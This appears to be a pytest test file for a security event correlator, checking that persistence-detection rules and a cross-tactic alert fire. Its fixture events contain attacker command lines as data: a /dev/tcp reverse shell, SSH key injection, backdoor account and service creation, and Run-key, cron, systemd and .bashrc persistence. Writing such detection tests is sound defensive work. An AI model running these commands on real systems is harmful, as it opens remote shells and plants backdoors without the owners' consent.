from __future__ import annotations

from pathlib import Path
import os
from urllib.parse import urlsplit, urlunsplit

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/12", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def make_event(category: str, **fields):
    fields["event.category"] = category
    fields.setdefault("host.name", "persist-host")
    fields.setdefault("timestamp", "2026-12-08T12:00:00Z")
    return decode_event(fields)


def test_persistence_rules_validate_and_hot_reload():
    registry = RuleRegistry(RULES_DIR)
    rules = registry._read_files()
    persistence = {rule.rule_id: rule for rule in rules if rule.rule_id in {str(n) for n in range(7001, 7007)}}
    assert set(persistence) == {str(n) for n in range(7001, 7007)}
    assert all(persistence[str(n)].threshold == 1 for n in range(7001, 7007))

    import asyncio

    async def reload_rules():
        await registry.load_initial()
        return await registry.reload()

    result = asyncio.run(reload_rules())
    assert result["rejected"] == []
    assert registry.snapshot
    assert {rule.rule_id for rule in registry.snapshot} >= set(persistence)


def test_windows_persistence_event_normalization():
    registry_event = decode_event({"EventID": "13", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "Details": "C:\\Updater.exe"})
    assert registry_event.event_category == "registry"
    assert registry_event.field_value("registry.target_object").endswith(r"CurrentVersion\Run\Updater")
    assert registry_event.field_value("registry.details") == "C:\\Updater.exe"
    for code, action in (("4698", "scheduled_task_created"), ("4720", "user_account_created"), ("7045", "service_installed")):
        normalized = decode_event({"EventID": code, "Computer": "persist-host"})
        assert normalized.event_category == "process"
        assert normalized.event_code == code
        assert normalized.event_action == action


@pytest.mark.asyncio
async def test_persistence_rule_detections(redis_store):
    engine = Correlator(redis_store, [rule.model_dump() for rule in RuleRegistry(RULES_DIR)._read_files()])

    cases = [
        ("7001", make_event("process", **{"process.name": "crontab", "process.command_line": "crontab -e"}), 11),
        ("7001", make_event("file", **{"file.path": "/etc/cron.d/backdoor", "file.name": "backdoor"}), 11),
        ("7002", make_event("file", **{"file.path": "/root/.ssh/authorized_keys", "file.name": "authorized_keys"}), 11),
        ("7002", make_event("process", **{"process.command_line": 'echo "ssh-rsa AAAA" >> ~/.ssh/authorized_keys'}), 11),
        ("7003", make_event("file", **{"file.path": "/etc/systemd/system/updater.service", "file.name": "updater.service"}), 11),
        ("7003", make_event("process", **{"process.name": "systemctl", "process.command_line": "systemctl enable updater.service"}), 11),
        ("7004", make_event("process", **{"process.command_line": "echo payload >> ~/.bashrc"}), 7),
        ("7005", make_event("process", **{"process.name": "reg.exe", "process.command_line": r"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d payload"}), 11),
        ("7005", decode_event({"EventID": "13", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "Details": "C:\\Updater.exe", "Computer": "persist-host"}), 11),
        ("7006", make_event("process", **{"process.name": "useradd", "process.command_line": "useradd -m -s /bin/bash support"}), 11),
        ("7006", make_event("process", **{"process.name": "net.exe", "process.command_line": "net user backdoor Pass123! /add"}), 11),
        ("7006", make_event("process", **{"process.name": "sc.exe", "process.command_line": "sc.exe create BackdoorSvc binPath= C:\\payload.exe"}), 11),
        ("7006", decode_event({"EventID": "4720", "TargetUserName": "backdoor", "Computer": "persist-host"}), 11),
        ("7006", decode_event({"EventID": "7045", "ServiceName": "BackdoorSvc", "Computer": "persist-host"}), 11),
    ]
    for rule_id, event, severity in cases:
        alerts = await engine.evaluate(event)
        match = next((alert for alert in alerts if alert.rule_id == rule_id), None)
        assert match is not None, f"expected rule {rule_id} for {event.model_dump()}"
        assert match.severity == severity


@pytest.mark.asyncio
async def test_execution_plus_persistence_emits_cross_tactic_alert(redis_store):
    rules = [rule.model_dump() for rule in RuleRegistry(RULES_DIR)._read_files()]
    engine = Correlator(redis_store, rules)
    execution = make_event("process", **{
        "process.name": "bash", "process.command_line": "bash -i /dev/tcp/198.51.100.8/4444",
        "host.name": "chain-host", "source.ip": "198.51.100.8",
    })
    persistence = make_event("file", **{
        "file.path": "/home/user/.ssh/authorized_keys", "file.name": "authorized_keys",
        "host.name": "chain-host", "source.ip": "198.51.100.8",
    })
    first = await engine.evaluate(execution)
    assert any(alert.rule_id == "6001" for alert in first)
    later = await engine.evaluate(persistence)
    assert any(alert.rule_id == "7002" for alert in later)
    chain = next(alert for alert in later if alert.rule_id == "9001")
    assert chain.severity == 15
    assert {"6001", "7002"} <= set(chain.correlated_rule_ids)
